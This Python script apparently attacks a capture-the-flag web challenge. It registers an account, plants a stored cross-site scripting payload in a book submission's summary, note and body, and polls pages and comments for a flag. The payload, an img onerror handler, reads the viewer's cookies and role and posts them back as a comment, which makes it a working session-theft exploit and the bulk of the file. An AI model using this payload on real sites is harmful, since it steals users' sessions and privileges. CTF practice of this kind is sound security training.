#!/usr/bin/env python3
import re
import secrets
import time
from pathlib import Path
from urllib.parse import urljoin

import requests

BASE = "http://chal2.teagod.tech:3000/"
OUT = Path(__file__).with_suffix("").parent / "submit_pages"
OUT.mkdir(exist_ok=True)


def save(name, resp):
    p = OUT / f"{name}.html"
    p.write_text(resp.text, encoding="utf-8", errors="replace")
    print(f"\n=== {name} {resp.status_code} {resp.url} ===")
    print(f"location={resp.headers.get('location')} set-cookie={resp.headers.get('set-cookie')}")
    print(resp.text[:1800].replace("\n", "\\n"))
    for m in re.finditer(r"""(?:href|src|action|data-book-id)=["']([^"']+)""", resp.text, re.I):
        print(f"attr: {m.group(1)}")
    for m in re.finditer(r"NHNC\{[^}]+\}", resp.text):
        print(f"FLAG_IN_HTML {m.group(0)}")


def main():
    s = requests.Session()
    user = "cx" + secrets.token_hex(6)
    pw = "Pw!" + secrets.token_hex(8)
    marker = "MKR_" + secrets.token_hex(6)
    print(f"ACCOUNT {user} {pw} marker={marker}")
    save("register", s.post(urljoin(BASE, "/register"), data={"username": user, "password": pw}, timeout=10))
    payload = (
        f"<img src=x onerror=\"fetch('/api/books/'+document.querySelector('[data-book-id]').dataset.bookId+'/comments',"
        f"{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify({{content:'XSS-'+document.cookie+'-'+document.documentElement.dataset.viewerRole+'-{marker}'}})}})\">"
    )
    data = {
        "title": "Codex title " + marker,
        "summary": "Codex summary " + marker + " " + payload,
        "author_note": "Codex note " + marker + " " + payload,
        "content": "Codex body " + marker + "\n" + payload,
    }
    save("submit_post", s.post(urljoin(BASE, "/submit"), data=data, timeout=10, allow_redirects=True))
    for i in range(12):
        r = s.get(urljoin(BASE, "/my-books"), timeout=10)
        save(f"my_books_{i}", r)
        links = sorted(set(re.findall(r'href="([^"]+)"', r.text)))
        detail_links = [x for x in links if "/books/" in x and "lemontea" not in x]
        print(f"detail_links={detail_links}")
        for link in detail_links:
            save(f"detail_{i}_{re.sub(r'[^A-Za-z0-9]+', '_', link)}", s.get(urljoin(BASE, link), timeout=10))
        api_ids = sorted(set(re.findall(r'data-book-id="([^"]+)"', r.text)))
        for bid in api_ids:
            ar = s.get(urljoin(BASE, f"/api/books/{bid}/comments"), timeout=10)
            print(f"API_COMMENTS {bid} {ar.status_code} {ar.text[:1000]}")
        if re.search(r"NHNC\{[^}]+\}", r.text):
            break
        time.sleep(3)


if __name__ == "__main__":
    main()
